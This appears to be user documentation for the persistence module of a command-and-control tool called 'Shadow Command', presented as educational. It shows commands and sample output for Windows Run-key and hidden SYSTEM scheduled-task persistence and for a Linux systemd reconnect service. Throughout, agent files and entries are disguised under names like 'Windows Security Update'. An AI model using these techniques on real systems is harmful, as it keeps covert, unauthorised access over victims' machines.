Persistence mechanisms in Shadow Command C2 demonstrate how malware maintains access to compromised systems across reboots and user sessions. This educational feature explores various persistence techniques for both Windows and Linux systems.

## Windows Persistence Methods
All methods require the client executable to be located in the same C2 directory. If it’s not present, an upload window will appear prompting you to select the client manually. 
### **Registry-Based Persistence**

#### **User-Level Registry Persistence (HKCU)**
```bash
# Command: persist 1
persist 1
[*] Installing user-level registry persistence...
[*] Target: Current user startup applications
[*] Registry path: HKCU\Software\Microsoft\Windows\CurrentVersion\Run

# Process:
[*] Uploading agent to user directory...
[*] Target path: C:\Users\student\Documents\winupdate_a8b9c2d1.exe
[+] Agent uploaded successfully
[*] Creating registry entry...
[*] Registry key: "Windows Security Update"
[*] Registry value: "C:\Users\student\Documents\winupdate_a8b9c2d1.exe"
[+] User-level persistence installed successfully
```

#### **System-Level Registry Persistence (HKLM)**
```bash
# Command: persist 2 (Requires Administrator privileges)
persist 2
[*] Installing system-level registry persistence...
[*] Target: All users startup applications
[*] Registry path: HKLM\Software\Microsoft\Windows\CurrentVersion\Run
[*] Requires: Administrator privileges

# Process:
[*] Uploading agent to system directory...
[*] Target path: C:\ProgramData\Microsoft\Windows\winsvc_f5e8d7c3.exe
[+] Agent uploaded to system location
[*] Creating system registry entry...
[*] Registry key: "Windows Security Service"  
[*] Registry value: "C:\ProgramData\Microsoft\Windows\winsvc_f5e8d7c3.exe"
[+] System-level persistence installed successfully
```

### **Scheduled Task Persistence**
```bash
# Command: persist 3
persist 3
[*] Creating scheduled task persistence...
[*] Task name: Windows Security Manager
[*] Trigger: At user logon (any user)
[*] Principal: SYSTEM account with highest privileges
[*] Action: Execute beacon with SYSTEM context

# PowerShell task creation:
[*] Executing PowerShell scheduled task creation...
$action = New-ScheduledTaskAction -Execute 'C:\ProgramData\agent.exe'
$trigger = New-ScheduledTaskTrigger -AtLogon  
$principal = New-ScheduledTaskPrincipal -GroupId 'SYSTEM' -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -Hidden

[+] Scheduled task registered successfully
```

## Linux Persistence Methods

### **Systemd Service Persistence**
```bash
-t option is the time that the service use to attempt to reconnect to the C2 server once disconnected.
# Command: persist -t <seconds>
persist -t 300
[*] Installing Linux systemd persistence...
[*] Service restart interval: 300 seconds (5 minutes)
[*] Target: systemd service with automatic restart

# Service creation:
[*] Creating systemd service file...
[*] Service name: shadow-security.service
[*] Service path: /etc/systemd/system/shadow-security.service

[+] Systemd service created successfully
[*] Enabling service for automatic startup...
[*] Starting service...
[+] Linux persistence installed - agent will restart every 5 minutes
```

### **Linux Persistence Cleanup**
```bash
# Command: cleanup_persist
cleanup_persist
[*] Removing all Linux persistence mechanisms...

# Cleanup process:
[*] 1/5 - Stopping systemd service...               ✓ SUCCESS
[*] 2/5 - Removing service file...                  ✓ SUCCESS
[*] 3/5 - Cleaning crontab entries...               ✓ SUCCESS  
[*] 4/5 - Restoring profile scripts...              ✓ SUCCESS
[*] 5/5 - Removing agent files...                   ✓ SUCCESS

[+] Linux persistence cleanup completed
[*] System restored to original state
```
